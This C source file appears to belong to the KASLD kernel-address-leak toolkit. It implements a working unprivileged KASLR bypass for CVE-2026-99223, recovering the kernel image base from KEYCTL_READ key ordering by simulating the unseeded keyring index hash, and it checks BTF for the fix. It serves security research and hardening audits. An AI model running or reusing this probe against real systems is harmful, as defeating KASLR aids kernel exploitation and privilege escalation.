// This file is part of KASLD - https://github.com/bcoles/kasld
//
// Recover the kernel image base from the order KEYCTL_READ returns a keyring's
// keys in (CVE-2026-99223, fixed upstream by de891c73c1cf in v7.4).
//
// A keyring stores its keys in an associative array (lib/assoc_array.c) and
// KEYCTL_READ copies their serial numbers out in traversal order. Before the
// fix, the array index was derived from an unseeded hash of the key's type
// pointer, a truncated domain-tag pointer and the description:
//
//     hash_key_type_and_desc()  // security/keys/keyring.c, pre-de891c73c1cf
//
// folding the raw &key_type_user and &default_domain_tag — two kernel-image
// globals that move with KASLR — into the first index word. The ordering is
// therefore a public, deterministic function of those two addresses. An
// unprivileged process adds keys with known descriptions, reads the resulting
// order, and tests each candidate image base: a wrong base cannot reproduce the
// observed order, so the base that does is the true one.
//
// A node of the array is a flat bucket — a leaf is placed in the highest free
// slot regardless of its index bits, and the index is consulted only when a
// full (16-leaf) node splits. Sixteen or fewer keys therefore carry no hash
// information at all; recovery needs at least seventeen, and about twenty pin
// the base uniquely on a typical build. The default of KEYRING_N keys clears
// every build observed, with margin.
//
//   Data leaked:      kernel image base (_text), via &key_type_user and
//                     &default_domain_tag folded into the keyring index.
//   Kernel subsystem: security/keys — keyring index (keyring.c) over
//                     lib/assoc_array.c.
//   Address type:     virtual (kernel image)
//   Method:           parsed (recovered from KEYCTL_READ ordering)
//   Privilege:        unprivileged — any process may add_key() user keys to a
//                     keyring it owns and KEYCTL_READ it. kptr_restrict-
//                     INDEPENDENT: serial numbers are not %p pointers.
//   Patch:            index hashed with a once-seeded SipHash over lazily
//                     assigned 64-bit type/domain IDs instead of the raw
//                     pointers (v7.4, commit de891c73c1cf). Present since v3.13
//                     (Fixes: b2a4df200d57) — live below each stable series'
//                     fix level, and on never-patched series.
//
// After the fix the index is a per-boot SipHash of small integer IDs, so no
// image base reproduces the observed order and the component emits nothing — a
// silent no-op, sound by construction. It also emits nothing unless a UNIQUE
// base reproduces the whole order, so a coincidental partial match cannot
// narrow anything.
//
// Engine fit: on a unique recovery the image base is emitted as a
// REGION_KERNEL_IMAGE base pin (CONF_HEURISTIC — the per-build offsets come
// from the uname fingerprint table, as in bpf_verifier_ksym.c /
// kernfs_ns_hash.c).
//
// Arch scope and the reason for it: the mechanism is architecture-independent,
// but RECOVERY is a search over the KASLR base grid, and testing one candidate
// costs an index hash plus an array simulation for every key — hundreds of
// times the work of a single-fold leak. An arch is supportable only when its
// grid is small enough to search in about a second (KEYRING_MAX_SLOTS). The
// offset table carries rows for the arches whose grid fits and for which build
// data exists; where a running build is absent from it, no base is pinned. The
// 17-key floor is inherent (fewer carry no information), so no cheaper sieve
// exists: arches with a large grid (notably aarch64) are out of reach by cost,
// not by soundness, and recover nothing here — a no-op, never a false pin. Both
// the index hash and the array stepping follow the kernel's word size
// (ASSOC_ARRAY_KEY_CHUNK_SIZE == BITS_PER_LONG), selected by this build's own
// word size, so 32- and 64-bit kernels are each modelled correctly.
//
// Mitigations:
//   Patched by seeding the index with a random SipHash key over integer IDs
//   (v7.4). No sysctl or capability gates the technique on an unpatched kernel;
//   the only environmental barrier is a keyring quota (keys/maxkeys) too small
//   to hold KEYRING_N keys.
//
// The channel was found and fixed by Kyle Zeng <kylebot@openai.com> in commit
// de891c73c1cf ("keys: make keyring indexes independent of kernel addresses"),
// reviewed and applied by the keys maintainer Jarkko Sakkinen
// <jarkko@kernel.org>. The commit message is the technique's reference (about
// 45 user keys on an x86-64 build with 16 MiB alignment); no separate reporter
// is credited and no standalone reproducer was published alongside the fix.
//
// References:
//   https://www.cve.org/CVERecord?id=CVE-2026-99223
//   https://github.com/torvalds/linux/commit/de891c73c1cf41ac8de12c07fa2c84d6a912ad0c
//   https://lore.kernel.org/r/20261013231251.56170-1-kylebot@openai.com
// ---
// <bcoles@gmail.com>

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include "include/kasld/hash.h"

#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <unistd.h>

/* assoc_array geometry (lib/assoc_array.c), unchanged by the fix. */
#define FAN 16
#define FAN_MASK (FAN - 1)
#define LEVEL_STEP 4

/* ASSOC_ARRAY_KEY_CHUNK_SIZE is BITS_PER_LONG, so the index fold and the slot
 * stepping follow the target kernel's word size. The probe binary is built for
 * (and run against) a kernel of the same width, so KASLD's own word size is the
 * correct choice. */
#define CHUNK_SIZE (__SIZEOF_LONG__ * 8)
typedef unsigned long chunk_t;

/* Keys added to drive the recovery. Sixteen or fewer carry no hash information
 * (a node is a flat bucket until it splits); about twenty pin the base
 * uniquely; this clears every observed build with margin. */
#define KEYRING_N 24
/* Bound on the base-grid search so it stays a ~1 s probe where it runs, and is
 * skipped where the grid is intractable. Testing one candidate costs an index
 * hash plus an array simulation per key (~2 us at KEYRING_N), so ~2^20 bounds
 * the worst case near a second. With the offset table (step KASLR_VIRT_ALIGN)
 * this admits every supported arch — x86_64 ~2^9, the small-range 32-bit arches
 * ~2^7-2^17, loongarch64 ~2^16 — and excludes aarch64 (~2^30), s390x and
 * powerpc64/le, whose grids hold far more bases than the cap. */
#define KEYRING_MAX_SLOTS (1UL << 20)

/* Upper bound on the array model's node pool: KEYRING_N leaves can force at
 * most KEYRING_N-1 internal splits, each adding two nodes. */
#define KEYRING_MAX_NODES (4 * KEYRING_N)

typedef int32_t key_serial_t;
#define KEY_SPEC_SESSION_KEYRING (-3)
#define KEYCTL_READ 11
#define KEYCTL_UNLINK 9

/* Per-build offsets of &key_type_user and &default_domain_tag from _text, keyed
 * on the FNV-1a-64 hash of the running kernel's full uname fingerprint
 * ("<release> <version>") — the same keying and hash as bpf_verifier_ksym.c /
 * kernfs_ns_hash.c. Both offsets are needed: the gap between the two symbols is
 * not constant across builds, so one offset plus a delta will not do. A zero
 * key_type_off marks an absent row. Rows are split into per-arch #if blocks
 * (the vocabulary.h arch dispatch), so each cross-compiled binary carries only
 * its own arch's table. */
struct kernel_info {
  uint64_t uname_hash;
  uint32_t key_type_off;       /* &key_type_user - _text; 0 = absent */
  uint32_t default_domain_off; /* &default_domain_tag - _text */
};

#ifdef __has_include
#if !__has_include("offsets/keyring_index_order.inc")
#error "offsets/keyring_index_order.inc missing — regenerate the offset table"
#endif
#endif
#include "offsets/keyring_index_order.inc"
#ifndef KASLD_OFFSETS_PRESENT
#error                                                                         \
    "offsets/keyring_index_order.inc did not define the table — regenerate it"
#endif
#undef KASLD_OFFSETS_PRESENT

#define KEYRING_ARRAY_SIZE(x) (sizeof(x) / sizeof((x)[0]))

KASLD_EXPLAIN(
    "Adds user keys with known descriptions to a new keyring and reads them "
    "back with KEYCTL_READ, which returns their serial numbers in "
    "associative-array traversal order. Before commit de891c73c1cf the array "
    "index was an unseeded hash of the key type pointer, the domain-tag "
    "pointer and the description, so the order is a deterministic function of "
    "two kernel-image addresses. Testing each candidate image base against the "
    "observed order recovers the unique base that reproduces it. Independent "
    "of kptr_restrict (serials are not %p); a silent no-op on a patched kernel "
    "(the seeded SipHash index reproduces no base) or where the KASLR grid is "
    "too large to search. When the running build is absent from the offset "
    "table the base cannot be pinned, but the kernel's BTF is read to report "
    "whether the index is still the affected raw-pointer hash or already the "
    "fixed seeded one.");

KASLD_META("method:parsed\n"
           "phase:inference\n"
           "discloses:virtual\n"
           "source:live\n"
           "cve:CVE-2026-99223\n"
           "patch:v7.4\n");

/* Multiply 64 bits by 32 bits to 96 and fold back, as the pre-fix kernel's
 * mult_64x32_and_fold() does. */
static uint64_t keyring_mult(uint64_t x, uint32_t y) {
  uint64_t hi = (uint64_t)(uint32_t)(x >> 32) * y;
  uint64_t lo = (uint64_t)(uint32_t)x * y;
  return lo + ((uint64_t)(uint32_t)hi << 32) + (uint32_t)(hi >> 32);
}

/* hash_key_type_and_desc() for a non-keyring key type. */
static chunk_t keyring_index_hash(uint64_t type, uint64_t domain,
                                  const char *desc, int desc_len) {
  uint64_t acc;
  chunk_t h;
  int off = 0, n;

  acc = keyring_mult(type, (uint32_t)(desc_len + 13));
  acc = keyring_mult(acc, 9207);
  acc = keyring_mult(acc, (uint32_t)domain);
  acc = keyring_mult(acc, 9207);

  while (off < desc_len) {
    uint32_t piece = 0;
    n = desc_len - off > 4 ? 4 : desc_len - off;
    memcpy(&piece, desc + off, (size_t)n);
    acc = keyring_mult(acc, piece);
    acc = keyring_mult(acc, 9207);
    off += n;
  }

  /* Fold down to the word size where unsigned long is 32 bits. */
  h = (chunk_t)acc;
  if (CHUNK_SIZE == 32)
    h = (chunk_t)(acc ^ (acc >> 32));

  /* Keyrings are squidged into slot 0 and everything else out of it. */
  if ((h & FAN_MASK) == 0)
    h |= (h >> (CHUNK_SIZE - LEVEL_STEP)) | 1;
  return h;
}

/* Mirrors lib/assoc_array.c (untouched by the fix): a node is a flat bucket, a
 * leaf goes in the highest free slot regardless of its key bits, and key bits
 * matter only when a full node splits. */
struct keyring_node {
  signed char kind[FAN]; /* 0 empty, 1 leaf, 2 child */
  short val[FAN];
};

struct keyring_arr {
  struct keyring_node pool[KEYRING_MAX_NODES];
  int npool;
  chunk_t h[KEYRING_N];
  int root;
};

static int keyring_seg(struct keyring_arr *a, int leaf, int level) {
  return (int)((a->h[leaf] >> (level & (CHUNK_SIZE - 1))) & FAN_MASK);
}

static int keyring_insert(struct keyring_arr *a, int leaf) {
  int ni, level = 0, i, j, slot, free_slot, next_slot;
  int cache[FAN + 1], same, i0, i1;
  struct keyring_node *n, *n0, *n1;

  if (a->root < 0) { /* insert_in_empty_tree */
    ni = a->npool++;
    memset(&a->pool[ni], 0, sizeof(*n));
    a->pool[ni].kind[0] = 1;
    a->pool[ni].val[0] = (short)leaf;
    a->root = ni;
    return 0;
  }

  ni = a->root;
  for (;;) { /* assoc_array_walk */
    slot = keyring_seg(a, leaf, level);
    if (a->pool[ni].kind[slot] != 2)
      break;
    ni = a->pool[ni].val[slot];
    level += LEVEL_STEP;
    if (level >= (int)CHUNK_SIZE)
      return -1; /* past chunk 0: unmodelled (does not arise below the floor) */
  }

  n = &a->pool[ni];
  free_slot = -1;
  for (i = 0; i < FAN; i++)
    if (n->kind[i] == 0)
      free_slot = i; /* HIGHEST free slot */
  if (free_slot >= 0) {
    n->kind[free_slot] = 1;
    n->val[free_slot] = (short)leaf;
    return 0;
  }

  for (i = 0; i < FAN; i++)
    cache[i] = (n->kind[i] == 2) ? 0xff : keyring_seg(a, n->val[i], level);
  cache[FAN] = keyring_seg(a, leaf, level);

  same = 1;
  for (i = 1; i <= FAN; i++)
    if (cache[i] != cache[0]) {
      same = 0;
      break;
    }
  if (same)
    return -1; /* all-one-segment shortcut (avoided by varied descriptions) */

  slot = -1;
  for (i = 0; i < FAN && slot < 0; i++) {
    if (cache[i] == 0xff)
      continue;
    for (j = i + 1; j <= FAN; j++)
      if (cache[j] == cache[i]) {
        slot = cache[i];
        break;
      }
  }
  if (slot < 0 || a->npool + 2 > KEYRING_MAX_NODES)
    return -1;

  i0 = a->npool++;
  i1 = a->npool++;
  n0 = &a->pool[i0];
  n1 = &a->pool[i1];
  memset(n0, 0, sizeof(*n0));
  memset(n1, 0, sizeof(*n1));
  n = &a->pool[ni];

  for (i = 0; i < FAN; i++) /* a child pointer cannot change slot */
    if (n->kind[i] == 2) {
      n0->kind[i] = 2;
      n0->val[i] = n->val[i];
    }
  if (n0->kind[slot] != 0)
    return -1;
  n0->kind[slot] = 2;
  n0->val[slot] = (short)i1;

  free_slot = -1;
  next_slot = 0;
  for (i = 0; i < FAN; i++) { /* assoc_array_split_node */
    if (n->kind[i] == 2)
      continue;
    if (cache[i] == slot) {
      n1->kind[next_slot] = 1;
      n1->val[next_slot++] = n->val[i];
    } else {
      do {
        free_slot++;
      } while (n0->kind[free_slot] != 0); /* LOWEST free slot */
      n0->kind[free_slot] = 1;
      n0->val[free_slot] = n->val[i];
    }
  }
  if (cache[FAN] != slot) {
    do {
      free_slot++;
    } while (n0->kind[free_slot] != 0);
    n0->kind[free_slot] = 1;
    n0->val[free_slot] = (short)leaf;
  } else {
    n1->kind[next_slot] = 1;
    n1->val[next_slot++] = (short)leaf;
  }
  if (next_slot <= 1)
    return -1;

  if (ni == a->root) {
    a->root = i0;
  } else {
    for (i = 0; i < a->npool; i++)
      for (j = 0; j < FAN; j++)
        if (a->pool[i].kind[j] == 2 && a->pool[i].val[j] == ni)
          a->pool[i].val[j] = (short)i0;
  }
  return 0;
}

static int g_outn;
static void keyring_iterate(struct keyring_arr *a, int ni, short *out) {
  int i;
  /* Leaves of this node in slot order, then descend into child slots in order.
   */
  for (i = 0; i < FAN; i++)
    if (a->pool[ni].kind[i] == 1)
      out[g_outn++] = a->pool[ni].val[i];
  for (i = 0; i < FAN; i++)
    if (a->pool[ni].kind[i] == 2)
      keyring_iterate(a, a->pool[ni].val[i], out);
}

/* Predict the KEYCTL_READ order for a candidate pair of addresses. Returns 0
 * and fills out[0..n) on success, -1 on an unmodelled path. */
static int keyring_predict(uint64_t type, uint64_t domain, char **desc,
                           const int *dl, int n, short *out) {
  static struct keyring_arr a;
  int i;

  a.npool = 0;
  a.root = -1;
  for (i = 0; i < n; i++)
    a.h[i] = keyring_index_hash(type, domain, desc[i], dl[i]);
  for (i = 0; i < n; i++)
    if (keyring_insert(&a, i) < 0)
      return -1;
  g_outn = 0;
  keyring_iterate(&a, a.root, out);
  return g_outn == n ? 0 : -1;
}

static key_serial_t keyring_add_key(const char *type, const char *desc,
                                    const void *pl, size_t pln,
                                    key_serial_t ring) {
  return (key_serial_t)syscall(__NR_add_key, type, desc, pl, pln, ring);
}

static long keyring_keyctl(int op, unsigned long a, unsigned long b,
                           unsigned long c) {
  return syscall(__NR_keyctl, op, a, b, c);
}

/* True when this arch's KASLR base grid is small enough to search inside the
 * cost bound. A false result puts the channel out of reach on this arch for
 * every build; a true result with no tabulated build is a different fact, and
 * one the BTF tell can still speak to. */
static int keyring_grid_searchable(void) {
  unsigned long lo = VIRT_TEXT_MIN_DEFAULT_CONFIG;
  unsigned long hi = VIRT_TEXT_MAX_DEFAULT_CONFIG;
  unsigned long step = (unsigned long)KASLR_VIRT_ALIGN;

  return step != 0 && hi > lo && (hi - lo) / step <= KEYRING_MAX_SLOTS;
}

/* This build's row, or NULL when the table has no row for the running uname. A
 * zero key_type_off marks a row that carries no offsets — the placeholder an
 * arch with no table of its own holds — so it never matches a fingerprint. */
static const struct kernel_info *keyring_lookup(const struct utsname *u) {
  char fp[512];
  uint64_t h;
  unsigned long i;

  kasld_uname_fingerprint(fp, sizeof fp, u);
  h = kasld_fnv1a64(fp);
  for (i = 0; i < KEYRING_ARRAY_SIZE(offsets); i++)
    if (offsets[i].key_type_off != 0 && offsets[i].uname_hash == h)
      return &offsets[i];
  return NULL;
}

/* ------------------------------------------------------------------ BTF tell
 *
 * Even with no offset row, the running kernel's own BTF type information says
 * whether the fix is present: de891c73c1cf gives `struct keyring_index_key` two
 * new members, `type_id` and `domain_id`. Their presence is an address-free,
 * unprivileged discriminator — it names nothing about the layout, only whether
 * the index is the seeded SipHash (fixed) or the raw-pointer hash (affected).
 * Returns 1 (seeded/fixed: the member is present), 0 (pre-fix: the struct is
 * present without it), or -1 (undetermined: no BTF, struct absent, or a blob in
 * the opposite byte order). */
#define KEYRING_BTF_MAGIC 0xeB9F
#define KEYRING_BTF_KIND_STRUCT 4
#define KEYRING_BTF_KIND_UNION 5

static size_t keyring_btf_trailing(uint32_t kind, uint32_t vlen) {
  switch (kind) {
  case 1:
    return 4; /* INT */
  case 3:
    return 12; /* ARRAY */
  case 4:      /* STRUCT */
  case 5:      /* UNION */
    return (size_t)vlen * 12;
  case 6: /* ENUM */
    return (size_t)vlen * 8;
  case 13: /* FUNC_PROTO */
    return (size_t)vlen * 8;
  case 14: /* VAR */
    return 4;
  case 15: /* DATASEC */
    return (size_t)vlen * 12;
  case 17: /* DECL_TAG */
    return 4;
  case 19: /* ENUM64 */
    return (size_t)vlen * 12;
  default:
    return 0;
  }
}

/* Named string from the string section, or NULL if the offset is out of range
 * or unterminated. */
static const char *keyring_btf_str(const char *strs, uint32_t str_len,
                                   uint32_t off) {
  if (off >= str_len || !memchr(strs + off, '\0', str_len - off))
    return NULL;
  return strs + off;
}

/* Parse a BTF blob; the file reader below supplies it. Split out so it can be
 * unit-tested on hand-built blobs (tests/test_keyring_index_order.c). */
static int keyring_btf_seeded(const unsigned char *buf, size_t len) {
  uint32_t hdr_len, type_off, type_len, str_off, str_len;
  const unsigned char *types;
  const char *strs;
  uint16_t magic;
  size_t tstart, sstart, off;

  if (len < 24)
    return -1;
  memcpy(&magic, buf, 2);
  if (magic != KEYRING_BTF_MAGIC)
    return -1; /* not native-endian BTF */
  memcpy(&hdr_len, buf + 4, 4);
  memcpy(&type_off, buf + 8, 4);
  memcpy(&type_len, buf + 12, 4);
  memcpy(&str_off, buf + 16, 4);
  memcpy(&str_len, buf + 20, 4);
  if ((size_t)hdr_len > len)
    return -1;
  tstart = (size_t)hdr_len + type_off;
  sstart = (size_t)hdr_len + str_off;
  if (tstart > len || (size_t)type_len > len - tstart)
    return -1;
  if (sstart > len || (size_t)str_len > len - sstart)
    return -1;
  types = buf + tstart;
  strs = (const char *)buf + sstart;

  off = 0;
  while (off + 12 <= type_len) {
    uint32_t name_off, info, size_or_type, kind, vlen, m;
    const char *tn;
    size_t trail;
    memcpy(&name_off, types + off, 4);
    memcpy(&info, types + off + 4, 4);
    memcpy(&size_or_type, types + off + 8, 4);
    kind = (info >> 24) & 0x1f;
    vlen = info & 0xffff;
    trail = keyring_btf_trailing(kind, vlen);
    if (trail > type_len - off - 12)
      break; /* malformed / truncated */

    tn = keyring_btf_str(strs, str_len, name_off);
    if ((kind == KEYRING_BTF_KIND_STRUCT || kind == KEYRING_BTF_KIND_UNION) &&
        tn && strcmp(tn, "keyring_index_key") == 0) {
      /* Found it: its members are the trailing records (12 bytes each: name,
       * type, offset). The post-fix member is enough to conclude. */
      for (m = 0; m < vlen; m++) {
        uint32_t mname;
        const char *mn;
        memcpy(&mname, types + off + 12 + (size_t)m * 12, 4);
        mn = keyring_btf_str(strs, str_len, mname);
        if (mn && strcmp(mn, "type_id") == 0)
          return 1; /* seeded / fixed */
      }
      return 0; /* struct present, no id member -> pre-fix */
    }
    off += 12 + trail;
  }
  return -1; /* struct not found */
}

static int keyring_index_seeded(void) {
  FILE *f = kasld_fopen("/sys/kernel/btf/vmlinux", "rb");
  unsigned char *buf;
  size_t cap = 1u << 20, len = 0;
  int verdict;

  if (!f)
    return -1;
  buf = malloc(cap);
  if (!buf) {
    fclose(f);
    return -1;
  }
  for (;;) {
    size_t r;
    if (len == cap) {
      unsigned char *nb;
      if (cap >= (64u << 20))
        break; /* BTF is a few MB; sanity cap */
      nb = realloc(buf, cap * 2);
      if (!nb) {
        free(buf);
        fclose(f);
        return -1;
      }
      buf = nb;
      cap *= 2;
    }
    r = fread(buf + len, 1, cap - len, f);
    len += r;
    if (r == 0)
      break;
  }
  fclose(f);
  verdict = keyring_btf_seeded(buf, len);
  free(buf);
  return verdict;
}

int main(int argc, char **argv) {
  static char bufs[KEYRING_N][32];
  char *desc[KEYRING_N];
  int dl[KEYRING_N];
  key_serial_t ring, ins[KEYRING_N], rd[KEYRING_N * 2];
  short observed[KEYRING_N], pred[KEYRING_N];
  const struct kernel_info *ki;
  struct utsname u;
  unsigned long lo, hi, step, off_t, off_d, b, found = 0;
  long got, surv = 0;
  int i, j;

  kasld_cli(argc, argv);
  /* Live host probe: adds keys to and reads the running kernel's keyrings; the
   * recovered base is this machine's, not reproducible from a captured tree. */
  if (kasld_skip_live_probe("keyring_index_order"))
    return 0;

  kasld_info(
      "checking keyring KEYCTL_READ index ordering (CVE-2026-99223) ...");

  /* An arch whose base grid exceeds the search bound is out of reach for every
   * build on it (aarch64, s390x, powerpc64/le). A searchable grid with no
   * tabulated build is a separate fact and takes the BTF tell below: an arch is
   * absent from the table for want of build data as readily as for cost, and
   * the grids of riscv32, mips, mips64 and ppc32 are all well inside the
   * bound. */
  if (!keyring_grid_searchable())
    return kasld_disp_absent(
        "the keyring ordering channel cannot run on this architecture: its "
        "KASLR base grid holds more candidates than the search bound");

  if (kasld_uname(&u) != 0) {
    kasld_err("uname() failed");
    return KASLD_EXIT_UNAVAILABLE;
  }

  ki = keyring_lookup(&u);
  if (!ki) {
    /* The grid is searchable but this build is not tabulated — either the arch
     * carries no table at all, or it carries one without this build. Pinning
     * needs the build's two symbol offsets, which only the per-build table
     * supplies, so the base cannot be recovered here. BTF still answers, with
     * no offsets, whether the fix is even present — so the gap in the table is
     * not reported as if it settled the target's exposure. */
    int seeded = keyring_index_seeded();
    kasld_info("build '%s' has no row in the keyring offset table", u.release);

    if (seeded == 1)
      /* The fix is present: a seeded SipHash over 64-bit ids. Not affected,
       * and a confirmed mitigation for the hardening report. */
      return kasld_disp_mitigation(
          "CVE-2026-99223",
          "keyring index is a seeded SipHash over 64-bit ids (BTF: "
          "keyring_index_key carries type_id/domain_id); not affected");

    if (seeded == 0)
      /* The pre-fix layout: the kernel is affected. The channel is present, so
       * nothing here is absent; the base is unpinnable only because the build's
       * offsets are not tabulated. */
      return kasld_disp_inconclusive(
          "the base cannot be pinned (this build is not in the offset table), "
          "but BTF shows the pre-fix keyring index with no type_id/domain_id: "
          "the kernel is AFFECTED - only its offsets are missing");

    /* No BTF to read: cannot pin and cannot judge the fix from here. Neither
     * the channel nor the fix is established, so neither is absent. */
    return kasld_disp_inconclusive(
        "the running build is not in the keyring offset table, so this channel "
        "is not evaluated here; this does NOT indicate the kernel is "
        "unaffected - the build's symbol offsets are simply not tabulated");
  }
  off_t = ki->key_type_off;
  off_d = ki->default_domain_off;

  /* Descriptions must be distinct AND of varying length: desc_len is the only
   * per-key input to the type fold, so equal lengths let a common factor in the
   * accumulator wipe out the low nibbles the array dispatches on. */
  for (i = 0; i < KEYRING_N; i++) {
    int rep = 1 + (i % 7), k = 0;
    for (j = 0; j < rep; j++)
      bufs[i][k++] = (char)('a' + (i % 26));
    bufs[i][k++] = (char)('0' + (i / 26));
    bufs[i][k] = '\0';
    desc[i] = bufs[i];
    dl[i] = k;
  }

  ring = keyring_add_key("keyring", "kasld_keyring_probe", NULL, 0,
                         KEY_SPEC_SESSION_KEYRING);
  if (ring < 0) {
    if (errno == EACCES || errno == EPERM) {
      kasld_err("add_key(keyring) denied (%s)", strerror(errno));
      return KASLD_EXIT_NOPERM;
    }
    kasld_err("add_key(keyring) unavailable (%s)", strerror(errno));
    return KASLD_EXIT_UNAVAILABLE;
  }
  for (i = 0; i < KEYRING_N; i++) {
    ins[i] = keyring_add_key("user", desc[i], "x", 1, ring);
    if (ins[i] < 0) {
      keyring_keyctl(KEYCTL_UNLINK, (unsigned long)ring,
                     KEY_SPEC_SESSION_KEYRING, 0);
      if (errno == EACCES || errno == EPERM) {
        kasld_err("add_key(user) denied (%s)", strerror(errno));
        return KASLD_EXIT_NOPERM;
      }
      kasld_err("add_key(user) unavailable (%s)%s", strerror(errno),
                errno == EDQUOT ? " - raise kernel/keys/maxkeys" : "");
      return KASLD_EXIT_UNAVAILABLE;
    }
  }

  got = keyring_keyctl(KEYCTL_READ, (unsigned long)ring, (unsigned long)rd,
                       sizeof(rd));
  keyring_keyctl(KEYCTL_UNLINK, (unsigned long)ring, KEY_SPEC_SESSION_KEYRING,
                 0);
  if (got < 0) {
    if (errno == EACCES || errno == EPERM) {
      kasld_err("keyctl(KEYCTL_READ) denied (%s)", strerror(errno));
      return KASLD_EXIT_NOPERM;
    }
    kasld_err("keyctl(KEYCTL_READ) unavailable (%s)", strerror(errno));
    return KASLD_EXIT_UNAVAILABLE;
  }
  got /= (long)sizeof(key_serial_t);
  if (got != KEYRING_N) {
    kasld_err("read %ld serials, expected %d", got, KEYRING_N);
    return KASLD_EXIT_UNAVAILABLE;
  }
  for (i = 0; i < KEYRING_N; i++) {
    observed[i] = -1;
    for (j = 0; j < KEYRING_N; j++)
      if (rd[i] == ins[j]) {
        observed[i] = (short)j;
        break;
      }
    if (observed[i] < 0) {
      kasld_err("unrecognised serial in keyring");
      return KASLD_EXIT_UNAVAILABLE;
    }
  }

  /* Walk the KASLR base grid, testing base + offset for each symbol. A wrong
   * base cannot reproduce the whole order, so a lone survivor is the true base.
   * The window is the default-config KASLR text range (every tabulated build
   * randomises with the standard alignment); step is the slot granularity. */
  lo = VIRT_TEXT_MIN_DEFAULT_CONFIG;
  hi = VIRT_TEXT_MAX_DEFAULT_CONFIG;
  step = (unsigned long)KASLR_VIRT_ALIGN;
  if (step == 0 || hi < lo || (hi - lo) / step > KEYRING_MAX_SLOTS) {
    kasld_err("KASLR grid too large to search on this arch");
    return KASLD_EXIT_UNAVAILABLE;
  }

  for (b = lo; b <= hi && b >= lo; b += step) {
    if (keyring_predict(b + off_t, b + off_d, desc, dl, KEYRING_N, pred) == 0 &&
        memcmp(observed, pred, (size_t)KEYRING_N * sizeof(short)) == 0) {
      if (++surv > 1)
        break; /* ambiguous — refuse to narrow */
      found = b;
    }
    if (b > hi - step) /* last step would wrap */
      break;
  }

  if (surv != 1) {
    kasld_err("no unique base reproduces the ordering "
              "(patched kernel, or build mismatch)");
    return 0; /* sound no-op: patched, or the order is not the pre-fix hash */
  }

  if (!kasld_addr_is_kernel_text(found)) {
    kasld_err("recovered base 0x%lx is not a plausible image base", found);
    return 0;
  }

  kasld_found("image base recovered from KEYCTL_READ ordering: 0x%lx", found);
  kasld_result_base(KASLD_TYPE_VIRT, REGION_KERNEL_IMAGE, found, "_text",
                    CONF_HEURISTIC);
  return 0;
}
